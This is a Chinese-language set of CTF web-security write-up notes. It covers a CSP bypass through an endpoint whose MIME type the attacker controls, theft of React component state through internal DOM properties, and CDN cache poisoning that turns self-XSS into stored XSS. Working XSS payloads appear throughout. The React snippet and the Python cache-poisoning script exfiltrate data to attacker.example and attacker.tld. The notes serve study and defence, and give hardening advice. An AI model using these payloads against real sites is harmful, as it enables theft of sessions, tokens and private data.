## 通过攻击者可控 MIME 类型加载同源脚本的 CSP 绕过（Midnight Sun CTF Finals 2018）

**模式（Mimisbrunnr）：** 端点 `/xss?xss=<payload>&mimis=<mime>` 回显 `payload`，其 `Content-Type` 由攻击者选择。CSP 为 `script-src 'self'`，并且设置了 `X-Content-Type-Options: nosniff`，因此普通 XSS 注入被阻止。但通过选择 `mimis=application/javascript`（或 Chrome 较宽松的 `jscript`），同源响应就可以通过 `<script src="/xss?...&mimis=jscript">` 作为脚本加载。

**利用：**
```html
<!-- Served by attacker's XSS injection point (another endpoint on the same origin) -->
<script src="/xss?xss=function%20WELCOME(){};var%20oooooo=0;/*&mimis=jscript"></script>
<script src="/xss?xss=*/payload;//&mimis=jscript"></script>
```
- 第一个请求夹带了无害的 token，同时也开启了一个块注释（`/*`）。
- 第二个请求关闭该注释（`*/`）并运行真正的 payload。
- 由于两个响应都来自 `self`，`script-src 'self'` 得以满足，即使浏览器在没有 `nosniff` 时通常会因 Content-Type 不同而拒绝它们。

**关键洞察：** `X-Content-Type-Options: nosniff` 可阻止 MIME 嗅探，但它不能覆盖服务器自己声明的 Content-Type。任何响应类型可由攻击者控制的端点 —— 即使是通过查询参数或 `Accept` 头间接控制 —— 在 `script-src 'self'` 下实际上都成了脚本 gadget。对此的防护方法是：为反射端点硬编码 `Content-Type`，且绝不把用户输入回显进响应头。

**参考：** Midnight Sun CTF Finals 2018 — writeup 10258

---

## 通过 __reactInternalInstance$ 提取 React 组件状态（RCTF 2018）

**模式：** 在 React 渲染的页面上，XSS 无法直接读取服务端状态，但每个由 React 管理的 DOM 节点都带有一个名为 `__reactInternalInstance$<random>` 的属性，它链接回 React Fiber 节点。从那里，`.return.stateNode.state`（或较新版本中的 `.memoizedState`）会暴露从未被序列化进 HTML 的组件状态。

**渗出 payload：**
```javascript
const key = Object.keys(document.querySelector('[data-react-root]'))
  .find(k => k.startsWith('__reactInternalInstance$'));
const fiber = document.querySelector('[data-react-root]')[key];
const state = fiber.return.stateNode.state;
fetch('https://attacker.example/log?s=' + encodeURIComponent(JSON.stringify(state)));
```

对于 React 17+，属性名是 `__reactFiber$<random>`，路径是 `.stateNode.memoizedState`。沿着 `.return` 向上遍历，直到遇到 `stateNode !== null` 的节点。

**关键洞察：** React 为了热重载和 devtools 支持，会把组件状态存储在 DOM 自身上。因此同一文档内的 XSS 拥有对 props 和 state 的完整读取权限，包括那些在客户端获取、从未回显进标记的值（认证 token、私聊内容、管理面板）。可通过在生产环境中剥离 `__reactFiber$`/`__reactInternalInstance$` 附加属性，或在上游阻止 XSS 来加固开发构建 —— 单靠 CSP 并不足够，因为读取状态发生在 CSP 本就允许的 JavaScript 中。

**参考：** RCTF 2018 — writeup 10125

---

## 通过 .js 用户名 + 存储型 self-XSS 的 CloudFlare 缓存投毒（CONFidence 2019 Teaser）

**模式：** 个人资料页存在存储型 self-XSS（例如对 `<select>` 的 `shoesize` 字段通过 `tabindex=1 contenteditable autofocus onfocus=...` 进行属性注入）。单独的 self-XSS 毫无用处 —— XSS 只会为个人资料的所有者触发。CDN 按 URL 扩展名而非 `Content-Type` 缓存，因此注册一个 URL 以 `.js` 结尾的用户名，会让 CDN 把 `/profile/<user>.js` 当作可缓存的静态 JS 资源。来自攻击者会话的一次登录状态命中就会污染共享边缘缓存：此后每一位访问者 —— 包括挑战赛的管理员 bot —— 都会收到攻击者已认证的 HTML，从而在受害者的会话下执行该 XSS。

```python
# 1. Pick a region-matching VM so your cache hits land in the admin's region.
#    (CloudFlare is region-sharded; colocate with other challenge infra.)

# 2. Register a user whose name ends in .js
import requests, random
s = requests.Session()
s.get('http://target/login')
user = f'hfs-{random.randint(10**7, 10**8)}.js'
s.post('http://target/login', data=f'login={user}&password={user}',
       headers={'Content-Type': 'application/x-www-form-urlencoded'})

# 3. Store self-XSS via the shoesize select attribute injection
payload = ('fetch("/profile").then(e=>e.text()).then(f=>'
           'new Image().src="//attacker.tld/?"+/secret(.*)>/.exec(f)[0])')
raw = (
  '------B\r\nContent-Disposition: form-data; name="firstname"\r\n\r\nazz\r\n'
  '------B\r\nContent-Disposition: form-data; name="shoesize"\r\n\r\n'
  f'1 tabindex=1 contenteditable autofocus onfocus={payload}\r\n'
  '------B\r\nContent-Disposition: form-data; name="secret"\r\n\r\nasd\r\n'
  '------B--\r\n'
)
s.post(f'http://target/profile/{user}', data=raw,
       headers={'Content-Type': 'multipart/form-data; boundary=----B'})

# 4. Poison the edge cache: fetch once while logged in
s.get(f'http://target/profile/{user}')

# 5. Report the profile to the admin bot -> cached (authenticated) HTML is served
#    to the admin, XSS fires, attacker.tld logs ?secret=<flag>
```

**关键洞察：** CDN 按 URL 路径/扩展名缓存，而不是按响应 `Content-Type` 或 `Vary: Cookie` 缓存；`.js`（或 `.css`、`.svg`、`.ico`、`.png`）后缀常常会把按用户的页面变成全局共享的静态资源，从而把 self-XSS 转变成可蠕虫化的存储型 XSS。务必测试：在未认证请求中追加常见静态扩展名，是否会得到*相同*的已认证内容 —— 那就是投毒原语。CloudFlare 后面的管理员 bot 挑战赛尤其容易受影响；一旦被投毒，下一次管理员访问就会用其 cookie 执行你的 payload。

**参考：** CONFidence CTF 2019 Teaser — Web 50, writeup 13925。背景资料：[PortSwigger: Practical Web Cache Poisoning](https://portswigger.net/blog/practical-web-cache-poisoning)。
